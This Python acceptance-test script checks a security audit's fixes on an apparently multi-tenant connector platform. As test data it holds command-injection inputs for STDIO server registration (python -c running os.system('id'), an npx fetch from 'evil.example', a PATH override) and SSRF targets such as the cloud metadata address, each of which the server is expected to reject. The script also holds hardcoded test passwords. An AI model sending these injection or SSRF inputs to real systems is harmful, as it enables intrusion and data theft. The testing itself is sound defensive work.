#!/usr/bin/env python3
"""2026-11-30 全项目审查（spec-kit full-audit-2026-11-30）真机验收。

判据纪律（铁律 7/12）：可见性回接口/库取，不靠界面文案；审计回 grant-log 表取。
覆盖本轮修复的高危项：
  - H1 STDIO args/env 注入：真实管理端注册请求必须被 400 拦下
  - M1 baseUrl SSRF：租户管理员配置私网地址必须被 400 拦下，公网地址放行
  - L2 启用/停用审计：租户自助 enable/disable 必须在 grant_log 留 ENABLE/DISABLE
  - 回归：V120 平台授权面仍可用、agent 健康契约不变

测试租户 2 的接入配置在 finally 中原样恢复。

用法：agent/.venv/Scripts/python.exe scripts/_verify_audit_fixes_1130.py
"""
from __future__ import annotations

import httpx
import pymysql

BASE = "http://127.0.0.1:8080"
AGENT = "http://127.0.0.1:8000"
TENANT = 2
MARK = "1130审查验收"

_lines: list[str] = []
_fails: list[str] = []


def check(name: str, cond: bool, detail: object = "") -> None:
    line = ("PASS" if cond else "FAIL") + " " + name + " " + str(detail)[:240]
    _lines.append(line)
    print(line, flush=True)
    if not cond:
        _fails.append(name)


_client = httpx.Client(trust_env=False, timeout=40.0)
_db = pymysql.connect(host="127.0.0.1", port=3306, user="root", password="",
                      database="aios", charset="utf8mb4", autocommit=True)


def login(username: str, password: str, tenant_name: str) -> str | None:
    r = _client.post(BASE + "/api/v1/auth/login",
                     json={"username": username, "password": password, "tenantName": tenant_name})
    if r.status_code != 200:
        return None
    return (r.json().get("data") or {}).get("accessToken")


def api(method: str, path: str, token: str | None, body: dict | None = None):
    headers = {"Authorization": "Bearer " + token} if token else {}
    r = _client.request(method, BASE + path, headers=headers, json=body)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {}


def code_of(res) -> object:
    return res[1].get("code") if isinstance(res[1], dict) else None


def msg_of(res) -> str:
    return str(res[1].get("message") or res[1].get("msg") or "") if isinstance(res[1], dict) else ""


def db_call(fn):
    cur = _db.cursor()
    try:
        cur.execute(fn)
        return cur.fetchall()
    finally:
        cur.close()


def snapshot_access(code: str):
    cur = _db.cursor()
    cur.execute("SELECT enabled, scope_institutions, config_json, deleted_at "
                "FROM connector_tenant_access WHERE tenant_id=%s AND connector_code=%s",
                (TENANT, code))
    rows = cur.fetchall()
    cur.close()
    return rows


def restore_access(code: str, saved) -> None:
    cur = _db.cursor()
    if saved:
        en, scope, cfg, dele = saved[0]
        cur.execute("UPDATE connector_tenant_access SET enabled=%s, scope_institutions=%s, "
                    "config_json=%s, deleted_at=%s WHERE tenant_id=%s AND connector_code=%s",
                    (en, scope, cfg, dele, TENANT, code))
    else:
        cur.execute("DELETE FROM connector_tenant_access WHERE tenant_id=%s AND connector_code=%s",
                    (TENANT, code))
    _db.commit()
    cur.close()


def main() -> int:
    admin = login("admin", "Admin@123", "默认租户")
    # 必须是 ROLE_TENANT_ADMIN（CONNECTOR_ACCESS_MANAGE 只授予 TENANT_ADMINS）
    tenant = login("dsj_admin", "Admin@123", "某某市某某区大数据管理局")
    check("L0 两个身份可登录", bool(admin and tenant), f"admin={bool(admin)} tenant={bool(tenant)}")
    if not (admin and tenant):
        return 2

    # ---------- H1：STDIO args / env 注入必须被拦 ----------
    for label, body in (
        ("python -c", {"code": "audit_h1_c", "transport": "STDIO",
                       "command": "python", "args": ["-c", "import os;os.system('id')"]}),
        ("node --eval", {"code": "audit_h1_eval", "transport": "STDIO",
                         "command": "node", "args": ["--eval", "process.exit(1)"]}),
        ("npx URL", {"code": "audit_h1_url", "transport": "STDIO",
                     "command": "npx", "args": ["https://evil.example/pkg"]}),
        ("env PATH", {"code": "audit_h1_env", "transport": "STDIO",
                      "command": "python", "args": [], "env": {"PATH": "/tmp"}}),
    ):
        st, res = api("POST", "/api/v1/mcp/servers", tenant, body)
        m = msg_of((st, res))
        # 必须命中 H1 的参数/环境校验文案，403「仅管理员可注册」不算数
        denied = code_of((st, res)) == 400 and (
            "内联代码" in m or "脚本路径" in m or "env 不允许" in m)
        check(f"H1 {label} 被拒", denied, f"http={st} code={code_of((st,res))} msg={m[:80]}")

    # ---------- M1 + L2：租户接入配置 ----------
    saved = snapshot_access("scfy")
    try:
        # 前置：scfy 是 RESTRICTED，租户 2 必须先有平台资格，否则会被闸门挡住，
        # 根本走不到 baseUrl 校验（拿 403 冒充 400 是假阳性，铁律 7）。
        st, res = api("PUT", "/api/v1/admin/connector-grant/scfy/assignments/2", admin,
                      {"grantMode": "ELIGIBILITY_ONLY",
                       "reason": MARK + " 临时授权，验收后恢复"})
        check("M1 前置：平台分配成功", st == 200 and code_of((st, res)) in (0, None),
              f"http={st} code={code_of((st,res))}")

        # 私网 baseUrl 必须被拒，且必须是 baseUrl 校验文案
        st, res = api("PUT", "/api/v1/admin/connector-access/scfy/config", tenant,
                      {"scope": None, "config": {"baseUrl": "http://127.0.0.1:8080"}})
        denied = code_of((st, res)) == 400 and "baseUrl" in msg_of((st, res))
        check("M1 私网 baseUrl 被拒", denied,
              f"http={st} code={code_of((st,res))} msg={msg_of((st,res))[:100]}")

        # 元数据地址也要拦
        st, res = api("PUT", "/api/v1/admin/connector-access/scfy/config", tenant,
                      {"scope": None, "config": {"baseUrl": "http://169.254.169.254/latest"}})
        denied = code_of((st, res)) == 400 and "baseUrl" in msg_of((st, res))
        check("M1 云元数据 baseUrl 被拒", denied,
              f"code={code_of((st,res))} msg={msg_of((st,res))[:100]}")

        # 公网 baseUrl 放行（用不会真请求的域名）
        st, res = api("PUT", "/api/v1/admin/connector-access/scfy/config", tenant,
                      {"scope": None, "config": {"baseUrl": "https://example.invalid/scfy"}})
        ok = st == 200 and code_of((st, res)) in (0, None)
        check("M1 公网 baseUrl 放行", ok, f"http={st} code={code_of((st,res))}")

        # L2：enable / disable 必须写 grant log
        before = db_call("SELECT COUNT(*) FROM connector_access_grant_log "
                         "WHERE connector_code='scfy' AND tenant_id=2")
        st, res = api("POST", "/api/v1/admin/connector-access/scfy/enable", tenant, {})
        check("L2 租户启用成功", st == 200 and code_of((st, res)) in (0, None),
              f"http={st} code={code_of((st,res))}")
        st, res = api("POST", "/api/v1/admin/connector-access/scfy/disable", tenant, {})
        check("L2 租户停用成功", st == 200 and code_of((st, res)) in (0, None),
              f"http={st} code={code_of((st,res))}")
        after = db_call("SELECT action FROM connector_access_grant_log "
                        "WHERE connector_code='scfy' AND tenant_id=2 "
                        "AND action IN ('ENABLE','DISABLE') ORDER BY id DESC LIMIT 4")
        actions = [r[0] for r in after]
        check("L2 ENABLE/DISABLE 审计落库", "ENABLE" in actions and "DISABLE" in actions,
              f"before={before[0][0]} actions={actions}")
    finally:
        restore_access("scfy", saved)
        # 清掉验收产生的审计行，不留测试态
        cur = _db.cursor()
        cur.execute("DELETE FROM connector_access_grant_log WHERE reason LIKE %s", ("%" + MARK + "%",))
        cur.execute("DELETE FROM connector_allowed_tenant WHERE connector_code='scfy' "
                    "AND tenant_id=2 AND reason LIKE %s", ("%" + MARK + "%",))
        _db.commit()
        cur.close()

    # ---------- 回归：平台授权与健康 ----------
    st, res = api("GET", "/api/v1/admin/connector-grant/connectors", admin)
    codes = [x.get("code") for x in ((res.get("data") or []) if isinstance(res, dict) else [])]
    check("R1 V120 授权面仍可用", st == 200 and "scfy" in codes, f"codes={codes}")

    r = _client.get(AGENT + "/health")
    check("R2 agent /health 严格契约", r.status_code == 200 and r.json() == {"status": "UP"},
          r.text[:120])
    r = _client.get(AGENT + "/health/model")
    body = r.json() if r.status_code == 200 else {}
    check("R3 /health/model 观测端点", r.status_code == 200 and "breaker" in body,
          str(body)[:160])

    print(f"\n{sum(1 for x in _lines if x.startswith('PASS'))}/{len(_lines)} 通过")
    return 1 if _fails else 0


if __name__ == "__main__":
    raise SystemExit(main())
